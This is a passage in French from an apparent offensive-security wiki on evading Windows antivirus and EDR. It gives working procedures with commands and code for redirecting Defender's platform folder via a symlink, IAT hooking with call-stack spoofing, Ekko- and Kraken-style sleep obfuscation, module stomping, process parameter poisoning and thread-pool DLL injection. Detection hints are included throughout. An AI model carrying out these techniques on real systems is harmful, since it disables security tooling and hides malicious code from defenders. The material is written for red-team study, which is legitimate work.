Il sélectionne le sous-dossier dont la chaîne de version est la plus élevée selon l’ordre lexicographique (par ex. `4.18.25070.5-0`), puis démarre les processus du service Defender à partir de ce dossier (en mettant à jour les chemins du service et du Registre en conséquence). Cette sélection fait confiance aux entrées de répertoire, y compris aux points d’analyse de répertoire (liens symboliques). Un administrateur peut exploiter cela pour rediriger Defender vers un chemin accessible en écriture par un attaquant et réaliser un chargement latéral de DLL ou perturber le service.<sup>[[21]](#references)[[22]](#references)</sup>

Préconditions
- Administrateur local (nécessaire pour créer des répertoires/liens symboliques dans le dossier Platform)
- Possibilité de redémarrer ou de déclencher une nouvelle sélection de la plateforme Defender (redémarrage du service au démarrage)
- Seuls des outils intégrés sont nécessaires (mklink)

Pourquoi cela fonctionne
- Defender bloque les écritures dans ses propres dossiers, mais sa sélection de plateforme fait confiance aux entrées de répertoire et choisit la version la plus élevée selon l’ordre lexicographique sans vérifier que la cible pointe vers un chemin protégé/de confiance.

Étapes détaillées (exemple)
1) Préparer un clone accessible en écriture du dossier de plateforme actuel, par ex. `C:\TMP\AV` :
```cmd
set SRC="C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.25070.5-0"
set DST="C:\TMP\AV"
robocopy %SRC% %DST% /MIR
```
2) Créer dans Platform un lien symbolique de répertoire pointant vers votre dossier et portant un numéro de version supérieur :
```cmd
mklink /D "C:\ProgramData\Microsoft\Windows Defender\Platform\5.18.25070.5-0" "C:\TMP\AV"
```
3) Déclencher la sélection (redémarrage recommandé) :
```cmd
shutdown /r /t 0
```
4) Vérifier que MsMpEng.exe (WinDefend) s’exécute depuis le chemin redirigé :
```powershell
Get-Process MsMpEng | Select-Object Id,Path
# or
wmic process where name='MsMpEng.exe' get ProcessId,ExecutablePath
```
Vous devriez constater que le nouveau chemin du processus se trouve sous `C:\TMP\AV\` et que la configuration du service/du Registre indique cet emplacement.

Options après exploitation
- Chargement latéral de DLL/exécution de code : déposer/remplacer les DLL que Defender charge depuis son répertoire d’application afin d’exécuter du code dans les processus de Defender. Voir la section ci-dessus : [Chargement latéral de DLL et proxy](#dll-sideloading--proxying).
- Arrêt ou déni de service : supprimez le lien symbolique de version afin qu’au prochain démarrage, le chemin configuré ne soit plus résolu et que Defender ne démarre pas :
```cmd
rmdir "C:\ProgramData\Microsoft\Windows Defender\Platform\5.18.25070.5-0"
```

> [!TIP]
> Notez que cette technique ne permet pas à elle seule une élévation de privilèges ; elle nécessite des droits d’administrateur.

## <span class="translation-source-anchor" id="apiiat-hooking--call-stack-spoofing-with-pic-crystal-kit-style"></span>Hooking de l’API et de l’IAT, avec usurpation de la pile d’appels via du PIC (à la manière de Crystal Kit)

Les équipes rouges peuvent déplacer l’évasion à l’exécution depuis l’implant C2 vers le module cible lui-même en accrochant sa table d’adresses d’importation (IAT) et en redirigeant certaines API vers du code indépendant de la position (PIC) contrôlé par l’attaquant. Cette approche généralise l’évasion au-delà du petit éventail d’API exposées par de nombreux kits (p. ex. CreateProcessA) et étend les mêmes protections aux BOF et aux DLL de post-exploitation.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

Approche générale
- Chargez un blob PIC à côté du module cible à l’aide d’un chargeur réflexif (préfixé ou compagnon). Le PIC doit être autonome et indépendant de la position.
- Au chargement de la DLL hôte, parcourez son IMAGE_IMPORT_DESCRIPTOR et modifiez les entrées de l’IAT correspondant aux imports ciblés (p. ex. CreateProcessA/W, CreateThread, LoadLibraryA/W, VirtualAlloc) afin qu’elles pointent vers de fins wrappers PIC.
- Chaque wrapper PIC exécute des techniques d’évasion avant d’effectuer un appel terminal à l’adresse de l’API réelle. Les techniques d’évasion habituelles comprennent :
  - Masquer/démasquer la mémoire pendant l’appel (p. ex. chiffrer les régions du beacon, passer de RWX à RX, changer les noms ou permissions des pages), puis restaurer l’état après l’appel.
  - Usurpation de la pile d’appels : construisez une pile anodine et effectuez une transition vers l’API cible afin que l’analyse de la pile d’appels aboutisse aux frames attendues.<sup>[[9]](#references)</sup>
- Pour assurer la compatibilité, exportez une interface permettant à un script Aggressor (ou équivalent) d’enregistrer les API à accrocher pour Beacon, les BOF et les DLL de post-exploitation.

Pourquoi utiliser le hooking de l’IAT ici
- Fonctionne avec tout code qui utilise l’import accroché, sans modifier le code de l’outil ni dépendre de Beacon pour relayer des API particulières.
- Prend en charge les DLL de post-exploitation : accrocher LoadLibrary* permet d’intercepter les chargements de modules (p. ex. System.Management.Automation.dll, clr.dll) et d’appliquer les mêmes techniques de masquage et d’évasion de pile à leurs appels d’API.
- Rétablit l’utilisation fiable des commandes de post-exploitation qui créent des processus face aux détections fondées sur la pile d’appels, en enveloppant CreateProcessA/W.

Exemple minimal de hook IAT (pseudocode C/C++ x64)
```c
// For each IMAGE_IMPORT_DESCRIPTOR
//  For each thunk in the IAT
//    if imported function == "CreateProcessA"
//       WriteProcessMemory(local): IAT[idx] = (ULONG_PTR)Pic_CreateProcessA_Wrapper;
// Wrapper performs: mask(); stack_spoof_call(real_CreateProcessA, args...); unmask();
```
Remarques
- Appliquez le correctif après les relocalisations et l’ASLR, mais avant la première utilisation de l’import. Les chargeurs réflexifs comme TitanLdr/AceLdr montrent comment effectuer le hooking dans le DllMain du module chargé.
- Gardez les wrappers compacts et compatibles avec le PIC ; résolvez l’API réelle à l’aide de la valeur d’origine de l’IAT capturée avant le correctif, ou via LdrGetProcedureAddress.
- Utilisez des transitions de RW vers RX pour le PIC et évitez de laisser des pages à la fois inscriptibles et exécutables.

Stub d’usurpation de la pile d’appels
- Les stubs PIC de type Draugr construisent une fausse chaîne d’appels (avec des adresses de retour dans des modules anodins), puis basculent vers l’API réelle.
- Cela déjoue les détections qui s’attendent à trouver les piles canoniques de Beacon/BOF lors des appels à des API sensibles.
- Associez-les aux techniques de découpage de pile et de couture de pile afin de se retrouver dans les frames attendues avant le prologue de l’API.

Intégration opérationnelle
- Ajoutez le chargeur réflexif au début des DLL post-exécution afin que le PIC et les hooks s’initialisent automatiquement au chargement de la DLL.
- Utilisez un script Aggressor pour enregistrer les API cibles afin que Beacon et les BOF bénéficient de la même méthode d’évasion en toute transparence, sans modification du code.

Considérations relatives à la détection et au DFIR
- Intégrité de l’IAT : entrées pointant vers des adresses hors image (tas/anonymes) ; vérification périodique des pointeurs d’importation.
- Anomalies de pile : adresses de retour n’appartenant pas aux images chargées ; transitions brusques vers du PIC hors image ; ascendance incohérente de RtlUserThreadStart.
- Télémétrie du chargeur : écritures en processus dans l’IAT, activité précoce de DllMain modifiant les thunks d’importation, régions RX inattendues créées au chargement.
- Évasion du chargement d’images : si vous interceptez LoadLibrary*, surveillez les chargements suspects d’assemblies d’automatisation/CLR corrélés à des événements de masquage de mémoire.

Blocs de construction et exemples connexes
- Chargeurs réflexifs qui effectuent le correctif de l’IAT pendant le chargement (p. ex. TitanLdr, AceLdr)
- Hooks de masquage de mémoire (p. ex. simplehook) et PIC à découpage de pile (stackcutting)
- Stubs de falsification de pile d’appels PIC (p. ex. Draugr)


## <span class="translation-source-anchor" id="import-time-iat-hooking--sleep-obfuscation-crystal-palacepico"></span>Hooks IAT à l’importation et obfuscation du sommeil (Crystal Palace/PICO)

### <span class="translation-source-anchor" id="import-time-iat-hooks-via-a-resident-pico"></span>Hooks IAT au moment de l’importation via un PICO résident

Si vous contrôlez un chargeur réflexif, vous pouvez intercepter les imports **pendant** `ProcessImports()` en remplaçant le pointeur `GetProcAddress` du chargeur par un résolveur personnalisé qui vérifie d’abord les hooks :<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

- Créez un **PICO résident** (objet PIC persistant) qui subsiste après que le PIC du chargeur transitoire s’est libéré.
- Exportez une fonction `setup_hooks()` qui remplace le résolveur d’importation du chargeur (p. ex. `funcs.GetProcAddress = _GetProcAddress`).
- Dans `_GetProcAddress`, ignorez les imports par ordinal et utilisez une recherche de hooks fondée sur le hachage, comme `__resolve_hook(ror13hash(name))`. Si un hook existe, renvoyez-le ; sinon, déléguez à la véritable fonction `GetProcAddress`.
- Enregistrez les cibles des hooks à l’édition de liens avec les entrées Crystal Palace `addhook "MODULE$Func" "hook"`. Le hook reste valide puisqu’il réside dans le PICO résident.

Cela permet la **redirection de l’IAT au moment de l’importation** sans corriger la section de code de la DLL chargée après son chargement.

### <span class="translation-source-anchor" id="forcing-hookable-imports-when-the-target-uses-peb-walking"></span>Forcer les imports interceptables lorsque la cible utilise le parcours du PEB

Les hooks au moment de l’importation ne se déclenchent que si la fonction figure réellement dans l’IAT de la cible. Si un module résout les API par parcours du PEB et hachage (sans entrée d’importation), forcez un véritable import afin que le chemin `ProcessImports()` du chargeur le détecte :

- Remplacez la résolution des exports par hachage (p. ex. `GetSymbolAddress(..., HASH_FUNC_WAIT_FOR_SINGLE_OBJECT)`) par une référence directe, telle que `&WaitForSingleObject`.
- Le compilateur émet une entrée IAT, permettant l’interception lorsque le chargeur réflexif résout les imports.

### <span class="translation-source-anchor" id="ekko-style-sleepidle-obfuscation-without-patching-sleep"></span>Obfuscation du sommeil/de l’inactivité à la Ekko, sans modifier `Sleep()`

Au lieu de modifier `Sleep`, interceptez les **primitives réelles d’attente et d’IPC** utilisées par l’implant (`WaitForSingleObject(Ex)`, `WaitForMultipleObjects`, `ConnectNamedPipe`). Pour les longues attentes, enveloppez l’appel dans une chaîne d’obfuscation à la Ekko qui chiffre l’image en mémoire pendant l’inactivité :<sup>[[31]](#references)[[27]](#references)</sup>

- Utilisez `CreateTimerQueueTimer` pour planifier une séquence de rappels qui appellent `NtContinue` avec des trames `CONTEXT` préparées.
- Chaîne typique (x64) : définir l’image sur `PAGE_READWRITE` → chiffrer avec RC4 via `advapi32!SystemFunction032` sur l’image mappée entière → effectuer l’attente bloquante → déchiffrer avec RC4 → **rétablir les autorisations de chaque section** en parcourant les sections PE → signaler la fin.
- `RtlCaptureContext` fournit un modèle `CONTEXT` ; clonez-le dans plusieurs trames et définissez les registres (`Rip/Rcx/Rdx/R8/R9`) pour invoquer chaque étape.

Détail opérationnel : renvoyez « succès » pour les longues attentes (p. ex., `WAIT_OBJECT_0`) afin que l’appelant poursuive son exécution pendant que l’image est masquée. Ce modèle dissimule le module aux scanners pendant les périodes d’inactivité et évite la signature classique « `Sleep()` modifié ».

Pistes de détection (basées sur la télémétrie)
- Rafales de rappels `CreateTimerQueueTimer` pointant vers `NtContinue`.
- Utilisation de `advapi32!SystemFunction032` sur de grands tampons contigus de la taille d’une image.
- `VirtualProtect` appliqué à une grande plage, suivi du rétablissement personnalisé des autorisations de chaque section.

### <span class="translation-source-anchor" id="runtime-cfg-registration-for-sleep-obfuscation-gadgets"></span>Enregistrement CFG à l’exécution pour les gadgets d’obfuscation du sommeil

Sur les cibles où CFG est activé, le premier saut indirect vers un gadget au milieu d’une fonction, tel que `jmp [rbx]` ou `jmp rdi`, provoque généralement le plantage du processus avec `STATUS_STACK_BUFFER_OVERRUN`, car le gadget ne figure pas dans les métadonnées CFG du module. Pour maintenir les chaînes de type Ekko/Kraken actives dans les processus renforcés :<sup>[[30]](#references)</sup>

- Enregistrez chaque destination indirecte utilisée par la chaîne avec `NtSetInformationVirtualMemory(..., VmCfgCallTargetInformation, ...)` et des entrées `CFG_CALL_TARGET_VALID`.
- Pour les adresses situées dans des images chargées (`ntdll`, `kernel32`, `advapi32`), `MEMORY_RANGE_ENTRY` doit commencer à la **base de l’image** et couvrir sa **taille totale**.
- Pour les régions mappées manuellement/PIC/modifiées, utilisez plutôt la **base d’allocation** et la taille de l’allocation.
- Marquez non seulement le gadget de dispatch, mais aussi les fonctions exportées atteintes indirectement (`NtContinue`, `SystemFunction032`, `VirtualProtect`, `GetThreadContext`, `SetThreadContext`, appels système d’attente/d’événement) ainsi que toutes les sections exécutables contrôlées par l’attaquant qui deviendront des cibles indirectes.

Cela transforme les chaînes de sommeil de type ROP/JOP, qui « ne fonctionnent que dans les processus sans CFG », en une primitive réutilisable pour `explorer.exe`, les navigateurs, `svchost.exe` et d’autres points de terminaison compilés avec `/guard:cf`.

### <span class="translation-source-anchor" id="cet-safe-stack-spoofing-for-sleeping-threads"></span>Usurpation de pile compatible avec CET pour les threads en sommeil

Le remplacement complet de `CONTEXT` est bruyant et peut échouer sur les systèmes CET Shadow Stack, car un `Rip` usurpé doit tout de même correspondre à la pile fantôme matérielle. Une méthode plus sûre pour masquer le sommeil est la suivante :<sup>[[30]](#references)</sup>

- Choisissez un autre thread du même processus et lisez les limites de pile de son `NT_TIB`/TEB (`StackBase`, `StackLimit`) via `NtQueryInformationThread`.
- Sauvegardez le TEB/TIB réel du thread actuel.
- Capturez le contexte réel du thread endormi avec `GetThreadContext`.
- Copiez **uniquement** le `Rip` réel dans le contexte usurpé, en laissant intact l’état de pile et le `Rsp` usurpés.
- Pendant la période de veille, copiez le `NT_TIB` du thread usurpé dans le TEB actuel afin que les analyseurs de pile déroulent la pile dans une plage légitime.
- Une fois l’attente terminée, restaurez le TIB et le contexte de thread d’origine.

Cela préserve un pointeur d’instruction cohérent avec CET tout en induisant en erreur les analyseurs de pile des EDR qui se fient aux métadonnées de pile du TEB pour valider le déroulement.

### <span class="translation-source-anchor" id="apc-based-alternative-kraken-mask"></span>Alternative basée sur les APC : Kraken Mask

Si la répartition par file d’attente de minuteries est trop facilement reconnaissable par sa signature, la même séquence veille-chiffrement-usurpation-restauration peut être exécutée depuis un thread auxiliaire suspendu à l’aide d’APC en file d’attente :<sup>[[27]](#references)</sup>

- Créez un thread auxiliaire avec `NtTestAlert` comme point d’entrée.
- Mettez en file d’attente les trames `CONTEXT`/APC préparées avec `NtQueueApcThread` et traitez-les avec `NtAlertResumeThread`.
- Stockez l’état de la chaîne sur le tas plutôt que sur la pile auxiliaire afin d’éviter d’épuiser la pile de thread par défaut de 64 Ko.
- Utilisez `NtSignalAndWaitForSingleObject` pour signaler atomiquement l’événement de démarrage et bloquer l’exécution.
- Suspendez le thread principal avant de restaurer le TIB/contexte (`NtSuspendThread` → restauration → `NtResumeThread`) afin de réduire la fenêtre de course durant laquelle un scanner pourrait détecter une pile partiellement restaurée.

Cela remplace la signature `CreateTimerQueueTimer` + `NtContinue` par une signature thread auxiliaire/APC, tout en conservant les mêmes objectifs de masquage RC4 et d’usurpation de pile.

Autres pistes de détection
- `NtSetInformationVirtualMemory` avec `VmCfgCallTargetInformation` juste avant les périodes de veille, les attentes ou la répartition des APC.
- `GetThreadContext`/`SetThreadContext` encadrant `WaitForSingleObject(Ex)`, `NtWaitForSingleObject`, `NtSignalAndWaitForSingleObject` ou `ConnectNamedPipe`.
- `NtQueryInformationThread` suivi d’écritures directes dans les limites de pile du TEB/TIB du thread actuel.
- Chaînes `NtQueueApcThread`/`NtAlertResumeThread` qui atteignent indirectement `SystemFunction032`, `VirtualProtect` ou des fonctions auxiliaires de restauration des permissions de section.
- Utilisation répétée de signatures de gadgets courts, comme `FF 23` (`jmp [rbx]`) ou `FF E7` (`jmp rdi`), comme pivots de répartition dans des modules signés.


## <span class="translation-source-anchor" id="precision-module-stomping"></span>Écrasement précis de modules

L’écrasement de module exécute des charges utiles depuis la section **`.text` d’une DLL déjà mappée dans le processus cible** , au lieu d’allouer une mémoire exécutable privée facilement repérable ou de charger une nouvelle DLL sacrificielle. La cible de l’écrasement doit être une **image chargée adossée à un fichier sur disque** dont l’espace de code peut accueillir la charge utile sans corrompre les chemins de code encore nécessaires au processus.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="reliable-target-selection"></span>Sélection fiable de la cible

L’écrasement naïf de modules courants tels que `uxtheme.dll` ou `comctl32.dll` est fragile : la DLL peut ne pas être chargée dans le processus distant, et une région de code trop petite fera planter le processus. Une méthode plus fiable consiste à :

1. Énumérez les modules du processus cible et conservez une **liste d’inclusion contenant uniquement les noms** des DLL déjà chargées.
2. Générez d’abord la charge utile et notez sa **taille exacte en octets**.
3. Analysez les DLL candidates sur le disque et comparez **`.text` `Misc_VirtualSize`** , la section PE, à la taille de la charge utile. C’est plus important que la taille du fichier, car cela reflète la taille de la section exécutable **une fois mappée en mémoire**.
4. Analysez l’**Export Address Table (EAT)** et choisissez le RVA d’une fonction exportée comme décalage de départ pour l’écrasement.
5. Calculez le **rayon d’impact** : si la charge utile dépasse les limites de la fonction sélectionnée, elle écrasera les exports adjacents qui la suivent en mémoire.

Outils de reconnaissance et de sélection couramment utilisés :

```cmd
list-process-dlls.exe -p <PID> -n -o c:\payloads\modules.txt
python find-stompable-dlls.py -d c:\Windows\System32 -i c:\payloads\modules.txt <payload_size>
python dump-exports.py -f <dll_path>
python blast-radius.py -f <dll_path> -fnc <export_name> -s <payload_size>
```

Notes opérationnelles
- Privilégiez les DLL **déjà chargées** dans le processus distant afin d’éviter la télémétrie associée à `LoadLibrary` et aux chargements inattendus d’images.
- Privilégiez les exports rarement exécutés par l’application cible ; sinon, les chemins de code normaux risquent d’atteindre les octets écrasés avant ou après la création du thread.
- Les implants volumineux nécessitent souvent de remplacer l’intégration du shellcode sous forme de littéral de chaîne par un **tableau d’octets / un initialiseur entre accolades** , afin que le tampon complet soit correctement représenté dans le code source de l’injecteur.

Pistes de détection
- Écritures distantes dans des **pages exécutables adossées à une image** (`MEM_IMAGE`, `PAGE_EXECUTE*`), plutôt que dans les allocations privées RWX/RX plus courantes.
- Points d’entrée d’exports dont les octets en mémoire ne correspondent plus au fichier sous-jacent sur le disque.
- Threads distants ou changements de contexte qui commencent leur exécution dans un export légitime d’une DLL dont les premiers octets ont été récemment modifiés.
- Séquences suspectes de `VirtualProtect(Ex)` / `WriteProcessMemory` visant des pages `.text` de DLL, suivies de la création d’un thread.

## <span class="translation-source-anchor" id="process-parameter-poisoning-p3"></span>Empoisonnement des paramètres du processus (P3)

L’empoisonnement des paramètres du processus (P3) est une technique d’**injection de processus et d’évasion des EDR** qui évite la voie classique d’écriture distante (`VirtualAllocEx` + `WriteProcessMemory`). Au lieu de copier des octets dans une cible déjà en cours d’exécution, elle exploite le fait que Windows **copie certains paramètres de démarrage de `CreateProcessW` dans le processus enfant** et les stocke dans `PEB->ProcessParameters` (`RTL_USER_PROCESS_PARAMETERS`).<sup>[[28]](#references)[[29]](#references)</sup>

### <span class="translation-source-anchor" id="poisonable-carriers-copied-by-createprocessw"></span>Données porteuses pouvant être détournées et copiées par `CreateProcessW`

Les données porteuses utiles sont :

- `lpCommandLine` → `RTL_USER_PROCESS_PARAMETERS.CommandLine`
- `lpEnvironment` (avec `CREATE_UNICODE_ENVIRONMENT`) → `RTL_USER_PROCESS_PARAMETERS.Environment`
- `STARTUPINFO.lpReserved` → `RTL_USER_PROCESS_PARAMETERS.ShellInfo`

Contraintes pratiques relatives aux données porteuses :

- Pour `CreateProcessW`, `lpCommandLine` doit pointer vers une **mémoire inscriptible** et est limité à **32 767 caractères Unicode** , terminateur nul compris.
- `lpEnvironment` doit être un bloc d’environnement Unicode constitué de chaînes successives `NAME=VALUE\0`, suivies d’un `\0` supplémentaire.
- `lpReserved` est officiellement réservé ; le mappage `ShellInfo` doit donc être considéré comme un détail d’implémentation plutôt que comme un contrat documenté stable.

La création normale de processus devient ainsi le **mécanisme de transfert de charge utile**. L’opérateur crée le processus enfant avec des données de démarrage contrôlées par l’attaquant et laisse Windows effectuer la copie entre processus.

### <span class="translation-source-anchor" id="remote-lookup-flow-without-remote-write-apis"></span>Flux de recherche à distance sans API d’écriture à distance

Une fois le processus enfant créé, localisez le tampon copié à l’aide de primitives en **lecture seule** :

1. `NtQueryInformationProcess(ProcessBasicInformation)` → obtenir `PROCESS_BASIC_INFORMATION.PebBaseAddress`
2. Lire le `PEB` distant
3. Suivre `PEB.ProcessParameters`
4. Lire `RTL_USER_PROCESS_PARAMETERS`
5. Utiliser le pointeur sélectionné :
   - `parameters.CommandLine.Buffer`
   - `parameters.Environment`
   - `parameters.ShellInfo.Buffer`

Déroulement minimal :

```c
NtQueryInformationProcess(hProcess, ProcessBasicInformation, &pbi, sizeof(pbi), &retLen);
NtReadVirtualMemoryEx(hProcess, pbi.PebBaseAddress, &peb, sizeof(peb), &bytesRead, 0);
NtReadVirtualMemoryEx(hProcess, peb.ProcessParameters, &params, sizeof(params), &bytesRead, 0);
// params.CommandLine.Buffer / params.Environment / params.ShellInfo.Buffer
```

### <span class="translation-source-anchor" id="executing-the-copied-parameter-buffer"></span>Exécuter le tampon de paramètres copié

La région de paramètres copiée est généralement `RW`, et non exécutable. Une chaîne P3 courante consiste à :

1. Créer le processus normalement (sans le suspendre)
2. Rendre exécutable la page de paramètres choisie avec `NtProtectVirtualMemory` / `VirtualProtectEx`
3. Réutiliser le handle du thread principal déjà renvoyé dans `PROCESS_INFORMATION`
4. Rediriger l’exécution avec `NtSetContextThread` (`CONTEXT_CONTROL`, écraser `RIP`)

Contrairement aux méthodes classiques de détournement de thread, cela **ne nécessite pas** `SuspendThread` / `ResumeThread` ; le contexte peut être modifié directement à l’aide du handle du thread principal renvoyé.

Cela évite plusieurs API couramment surveillées pour l’injection :

- `VirtualAllocEx` / `NtAllocateVirtualMemory(Ex)`
- `WriteProcessMemory` / `NtWriteVirtualMemory`
- `CreateRemoteThread` / `NtCreateThreadEx`
- souvent aussi `SuspendThread` / `ResumeThread`

### <span class="translation-source-anchor" id="null-byte-limitation-and-staged-shellcode"></span>Limitation des octets nuls et shellcode par étapes

Les trois supports sont des **données de type chaîne** ou apparentées ; une charge utile brute contenant `0x00` est donc tronquée pendant le transfert. Une solution pratique consiste à utiliser une **première étape sans octets nuls** qui reconstruit les constantes à l’exécution, puis charge une deuxième étape arbitraire.

Un schéma simple consiste à synthétiser les constantes par XOR :

```asm
mov rax, XOR_A
mov r15, XOR_B
xor rax, r15 ; result = desired value, without embedding 0x00 bytes
```

Cela permet à la première étape de construire des chaînes sur la pile, des arguments d’API, des chemins de DLL ou un chargeur de shellcode de deuxième étape sans intégrer d’octets nuls au paramètre transporté.

### <span class="translation-source-anchor" id="stack-based-api-calls-from-the-first-stage"></span>Appels d’API basés sur la pile depuis la première étape

Lorsque la première étape doit appeler des API telles que `LoadLibraryA`, elle peut :

- empiler la chaîne/le tampon sur la pile du processus cible
- réserver les **32 octets d’espace fantôme x64**
- définir `RCX`, `RDX`, `R8`, `R9` sur des constantes ou des pointeurs relatifs à `RSP`
- maintenir `RSP` **aligné sur 16 octets** avant l’appel

Une deuxième étape peut ensuite être copiée depuis la pile dans une allocation `PAGE_READWRITE`, passée en `PAGE_EXECUTE_READ` avec `VirtualProtect`, puis exécutée par un saut, évitant ainsi une allocation RWX directe.

### <span class="translation-source-anchor" id="detection-ideas"></span>Pistes de détection

Pistes de détection intéressantes mentionnées par les auteurs :

- `VirtualProtectEx` / `NtProtectVirtualMemory` rendant exécutables des **pages de paramètres de processus**
- ce changement de protection suivi de `SetThreadContext` / `NtSetContextThread`
- lectures distantes du `PEB`, puis de `RTL_USER_PROCESS_PARAMETERS`
- valeurs inhabituellement longues ou à forte entropie de `lpCommandLine`, `lpEnvironment` ou `STARTUPINFO.lpReserved` lors de la création d’un processus

### <span class="translation-source-anchor" id="notes"></span>Remarques

- P3 est une **technique de transfert entre processus**, et non, à elle seule, une primitive d’exécution complète : le paramètre copié nécessite encore un changement de ses autorisations d’exécution et une méthode de redirection de l’exécution.
- `RtlCreateProcessReflection` / Dirty Vanity a été envisagé par les auteurs, mais rejeté, car il fait appel en interne à des primitives suspectes telles que `NtWriteVirtualMemory` et `NtCreateThreadEx`.

Pour transmettre une charge utile à un processus Windows **existant** au moyen de descriptions de threads, puis détourner l’adresse de retour d’un thread en attente, consultez [Appel par nom de thread et détournement d’un thread en attente](windows-process-injection-thread-name-calling-waiting-thread-hijacking.md).

## <span class="translation-source-anchor" id="console-stdin-pipe-injection"></span>Injection via un tube STDIN de console

Un processus enfant de console interactif peut également servir de **primitive de transfert de charge utile**. L’injecteur redirige l’entrée standard de l’enfant vers un tube et y envoie un marqueur suivi du code shell. Une fois que le programme de console a lu les données dans sa propre mémoire privée, l’injecteur repère ce tampon, le rend exécutable et redirige un thread enfant vers celui-ci. Cette méthode évite `VirtualAllocEx` et `WriteProcessMemory`, mais reste de l’injection de processus, et non un moyen général de contourner un EDR.<sup>[[41]](#references)</sup>

Malgré la description faisant référence à un « tube nommé », l’implémentation de référence appelle `CreatePipe`, qui crée un **tube anonyme**. Windows implémente les tubes anonymes à l’aide d’objets de tube portant des noms uniques en interne, mais la preuve de concept ne choisit pas de chemin `\\.\pipe\<name>` et n’appelle pas `CreateNamedPipe`. Elle crée des handles héritables avec un descripteur de sécurité par défaut, place le handle de lecture dans `STARTUPINFO.hStdInput`, définit `STARTF_USESTDHANDLES` et lance un nouveau processus enfant en activant l’héritage des handles. Par conséquent, cette PoC lance l’exécutable console fourni ; elle ne rattache pas son canal à un processus existant.<sup>[[41]](#references)[[42]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="reference-workflow"></span>Déroulement de référence

L’implémentation suit la chaîne suivante :<sup>[[41]](#references)</sup>

1. Créer des paires de tubes anonymes pour `STDIN` et `STDOUT` du processus enfant. Désactiver l’héritage sur les deux handles côté parent et fermer, dans le parent après la création du processus, les doublons côté enfant.
2. Lancer un exécutable interactif tel que `netsh.exe` ou `nslookup.exe` avec `CREATE_NEW_CONSOLE`. L’enfant hérite des handles standard redirigés.
3. Envoyer le tableau binaire complet `rawData` avec `WriteFile` via le handle `STDIN` côté parent. Le programme console consomme les octets et en conserve une copie dans l’une de ses régions privées validées.
4. Parcourir l’espace d’adressage de l’enfant avec `VirtualQueryEx`, lire les régions candidates `MEM_PRIVATE` avec `ReadProcessMemory`, puis rechercher le marqueur au début de `rawData`.
5. Modifier la protection du tampon découvert en `PAGE_EXECUTE_READWRITE` avec `VirtualProtectEx`.
6. Identifier le thread principal, le suspendre, définir `RIP` sur `found_address + 0x19` avec `NtSetContextThread`, puis le reprendre.

```powershell
InjectSetConsole.exe C:\Windows\System32\netsh.exe
```

L’implémentation fournie est spécifique à x64 : elle modifie `CONTEXT.Rip`, et sa charge utile intégrée est du shellcode x64. `rawData` commence par un marqueur de 25 octets ; les octets exécutables commencent donc à l’offset hexadécimal `0x19`. Lors du remplacement de la charge utile, conserver cette disposition ou mettre à jour ensemble le marqueur, le vecteur de recherche, la taille du tableau et l’offset d’exécution. Les commentaires du code source indiquent également que `0x0A`, `0x0D` et `0x1A` sont des caractères interdits. Ce déroulement ne modifie ni le jeton ni les privilèges de l’enfant.<sup>[[41]](#references)</sup>

Pour des exemples de petits utilitaires natifs et de compilation de charges utiles, voir [Charges utiles Windows en C](windows-local-privilege-escalation/windows-c-payloads.md).

## <span class="translation-source-anchor" id="thread-pool-callback-dll-injection-without-shellcode-dllparty"></span>Injection de DLL via un rappel de pool de threads, sans shellcode (DLLParty)

DLLParty adapte l’injection dans un pool de threads de type PoolParty afin qu’un worker existant de la cible appelle `LoadLibraryA`, au lieu d’exécuter un stub de rappel injecté. Son mécanisme de dispatch est une complétion `TP_DIRECT` mise en file d’attente sur le port de complétion d’E/S du pool cible. Cela ne contourne pas les autorisations du processus : la PoC appelle `OpenProcess(PROCESS_ALL_ACCESS)` et nécessite une mémoire cible lisible et inscriptible, ainsi que des handles d’usine de workers et de port de complétion pouvant être dupliqués.<sup>[[46]](#references)[[47]](#references)</sup>

Sous Windows x64, le worker transmet un pointeur vers son `TP_CALLBACK_INSTANCE` alloué sur la pile dans `RCX`, le premier argument du rappel. `LoadLibraryA` interprète ce même pointeur comme un `LPCSTR`. Dans le chemin testé, `TppWorkerThread` construit le pointeur à `RSP+0x178`, tandis que sa première écriture ordinaire dans cet objet a lieu à `RSP+0x1d0`. Un chemin de DLL terminé par un caractère nul et tenant dans ce préfixe de 0x58 octets peut donc occuper le début de l’instance sans être écrasé avant le dispatch. Il s’agit d’une observation propre à une version, et non d’une garantie documentée de l’ABI Windows.<sup>[[46]](#references)[[47]](#references)</sup>

Le déroulement de référence est le suivant :<sup>[[46]](#references)[[47]](#references)</sup>

1. Énumérer les handles de la cible avec `NtQuerySystemInformation(SystemHandleInformation)` et identifier `TpWorkerFactory` en interrogeant les types d’objets. Dupliquer un handle d’usine de workers et interroger `WorkerFactoryBasicInformation` ; `StartParameter` fournit le `TP_POOL` distant. Ignorer les usines pour lesquelles `TotalWorkerCount == 0`.
2. Lire `TP_POOL.CompletionPort` et parcourir la liste privée des workers du pool. Sur la version testée de Windows 10 19045 x64 (`ntdll.dll 10.0.19041.4842`), sa tête se trouve à `pool+0x60` ; chaque lien se trouve à `worker+0x10`, si bien que l’emplacement de l’instance de rappel à `worker+0x38` correspond à `link+0x28`. La PoC vérifie l’alignement des pointeurs, la réciprocité des liens, l’appartenance au pool, les identifiants de thread non nuls, les nœuds répétés et la stabilité de la tête de liste.
3. Écrire le chemin de la DLL dans **chaque** emplacement de worker récupéré, car n’importe quel worker peut consommer l’achèvement mis en file d’attente. Placer un `TP_DIRECT` avec `Callback = LoadLibraryA` dans une zone mémoire inscriptible du processus cible. La PoC utilise `last_slot-0x500` sur une pile de worker plutôt que `VirtualAllocEx` ; ce décalage est expérimental et ne doit pas entrer en conflit avec les données actives de la pile.
4. Dupliquer le handle du port d’achèvement du processus cible et appeler `ZwSetIoCompletion(port, remote_direct, 0, 0, 0)`. L’adresse distante de `TP_DIRECT` est la clé d’achèvement. Un worker existant appelle alors `LoadLibraryA` avec le pointeur d’instance de rappel écrasé, chargeant une DLL déjà accessible au processus cible.

